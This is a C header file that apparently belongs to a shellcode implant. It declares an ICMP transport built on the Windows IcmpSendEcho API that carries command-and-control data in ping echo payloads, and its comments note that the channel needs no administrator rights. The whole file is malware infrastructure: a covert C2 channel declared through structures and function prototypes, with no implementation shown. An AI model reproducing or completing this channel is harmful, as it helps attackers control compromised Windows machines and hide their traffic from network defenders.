#ifndef SHELLCODE_ICMP_TRANSPORT_H
#define SHELLCODE_ICMP_TRANSPORT_H

/*
 * ICMP transport layer using Windows IcmpSendEcho API.
 *
 * Uses iphlpapi.dll IcmpSendEcho which handles everything:
 * - No raw sockets needed (works without admin on modern Windows)
 * - No Winsock initialization needed
 * - Handles ICMP echo request + waits for reply in one call
 *
 * This is simpler than raw sockets and more reliable across Windows versions.
 */

#include "win_api.h"
#include <stdint.h>

/* ICMP_ECHO_REPLY structure (from iphlpapi) */
#pragma pack(push, 1)
typedef struct {
    uint32_t Address;
    uint32_t Status;
    uint32_t RoundTripTime;
    uint16_t DataSize;
    uint16_t Reserved;
    void    *Data;
    /* IP_OPTION_INFORMATION follows but we don't need it */
    uint8_t  Ttl;
    uint8_t  Tos;
    uint8_t  Flags;
    uint8_t  OptionsSize;
    void    *OptionsData;
} ICMP_ECHO_REPLY;
#pragma pack(pop)

/* Transport context */
typedef struct {
    HANDLE   icmp_handle;
    uint32_t dest_addr;       /* Network byte order */
    uint8_t  reply_buf[4096]; /* Buffer for IcmpSendEcho reply */
} icmp_transport_t;

/* Initialize ICMP transport to the given server IP.
 * Returns 0 on success. */
int icmp_transport_init(icmp_transport_t *ctx, const char *server_ip);

/* Close ICMP transport. */
void icmp_transport_close(icmp_transport_t *ctx);

/* Send ICMP echo request with `data` and receive the reply.
 * The reply data is written to reply_data/reply_len.
 * Returns 0 on success, -1 on timeout or error.
 *
 * Note: IcmpSendEcho is synchronous — it sends the echo request
 * and blocks until a reply is received or timeout expires.
 * The C2 reply data is in the echo reply's payload. */
int icmp_transport_exchange(icmp_transport_t *ctx,
                            const uint8_t *send_data, uint16_t send_len,
                            uint8_t *reply_data, uint16_t *reply_len,
                            uint32_t timeout_ms);

#endif /* SHELLCODE_ICMP_TRANSPORT_H */
